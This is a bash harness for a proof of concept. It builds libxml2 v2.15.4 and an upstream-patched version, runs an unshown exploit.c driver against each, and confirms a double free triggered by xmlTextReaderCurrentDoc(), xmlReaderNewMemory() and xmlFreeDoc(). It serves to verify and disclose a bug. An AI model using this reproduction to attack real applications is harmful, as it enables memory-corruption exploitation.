#!/usr/bin/env bash
# LibxmlDup — offline differential PoC: real libxml2 v2.15.4 vs upstream fix.
set -euo pipefail
cd "$(dirname "$0")"

ZIG="/home/millie/tools/toolchain/zig-linux-x86_64-0.14.0/zig"
CMAKE="/home/millie/tools/toolchain/cmake-3.29.3-linux-x86_64/bin/cmake"
NINJA_DIR="/home/millie/tools/toolchain/ninja_bin"
[ -x "$ZIG" ] || { echo "[-] zig not at $ZIG" >&2; exit 2; }
[ -x "$CMAKE" ] || { echo "[-] cmake not at $CMAKE" >&2; exit 2; }
export PATH="$(dirname "$ZIG"):$NINJA_DIR:$(dirname "$CMAKE"):$PATH"

BUILD="$PWD/build"
rm -rf "$BUILD"
mkdir -p "$BUILD"
trap 'rc=$?; echo "[!] run.sh failed (rc=$rc)" >&2; for f in "$BUILD/cmake.log" "$BUILD/ninja_vuln.log" "$BUILD/ninja_fixed.log"; do [ -f "$f" ] && { echo "--- $f ---" >&2; tail -15 "$f" >&2; }; done; exit $rc' ERR

echo "[*] extracting vendored libxml2 v2.15.4 (latest release tag)"
tar xzf vendor/libxml2-2.15.4.tar.gz -C "$BUILD"
SRC="$BUILD/libxml2-2.15.4"

echo "[*] configuring + building unmodified libxml2 v2.15.4 with zig cc"
export CC="zig cc"
"$CMAKE" -S "$SRC" -B "$BUILD/obj" -G Ninja \
    -DCMAKE_BUILD_TYPE=RelWithDebInfo \
    -DBUILD_SHARED_LIBS=OFF \
    -DLIBXML2_WITH_ZLIB=OFF \
    -DLIBXML2_WITH_ICONV=OFF \
    -DLIBXML2_WITH_ICU=OFF \
    -DLIBXML2_WITH_MODULES=OFF \
    -DLIBXML2_WITH_TESTS=OFF \
    -DLIBXML2_WITH_PROGRAMS=OFF \
    -DLIBXML2_WITH_PYTHON=OFF \
    -DLIBXML2_WITH_THREADS=OFF \
    -DLIBXML2_WITH_LEGACY=OFF > "$BUILD/cmake.log" 2>&1
ninja -C "$BUILD/obj" -j4 > "$BUILD/ninja_vuln.log" 2>&1
cp "$BUILD/obj/libxml2.a" "$BUILD/libxml2-vuln.a"
"$ZIG" cc -std=gnu11 -O1 -g -I"$SRC/include" -I"$BUILD/obj" \
    exploit.c "$BUILD/libxml2-vuln.a" -lm -o "$BUILD/exploit_vuln"

echo "[*] replacing xmlreader.c with upstream fixed version 83ef3a4 (includes 25e4149)"
cp vendor/xmlreader_fixed.c "$SRC/xmlreader.c"
ninja -C "$BUILD/obj" -j4 > "$BUILD/ninja_fixed.log" 2>&1
"$ZIG" cc -std=gnu11 -O1 -g -I"$SRC/include" -I"$BUILD/obj" \
    exploit.c "$BUILD/obj/libxml2.a" -lm -o "$BUILD/exploit_fixed"
trap - ERR

echo
echo "=== vulnerable: unmodified libxml2 v2.15.4 (commit 96498992) ==="
set +e
ulimit -c 0
vuln_out=$("$BUILD/exploit_vuln" 2>&1)
vuln_rc=$?
set -e
echo "$vuln_out"
echo "[*] vulnerable exit code: $vuln_rc"

echo
echo "=== fixed: same source + upstream 83ef3a4 xmlreader.c (includes 25e4149) ==="
set +e
fixed_out=$("$BUILD/exploit_fixed" 2>&1)
fixed_rc=$?
set -e
echo "$fixed_out"
echo "[*] fixed exit code: $fixed_rc"

echo
echo "=== result ==="
if [ "$vuln_rc" -ne 0 ] \
   && echo "$vuln_out" | grep -q "double free detected" \
   && [ "$fixed_rc" -eq 0 ] \
   && echo "$fixed_out" | grep -q "driver completed without abort"; then
    echo "[+] vulnerable v2.15.4 aborted in glibc double-free detection after xmlTextReaderCurrentDoc()+xmlReaderNewMemory()+xmlFreeDoc()"
    echo "[+] upstream 83ef3a4 / 25e4149 fix made the identical driver exit 0"
    echo "LIBXMLDUP-DOUBLE-FREE-CONFIRMED"
    exit 0
fi
echo "[!] Unexpected differential (vuln rc=$vuln_rc, fixed rc=$fixed_rc)"
exit 1
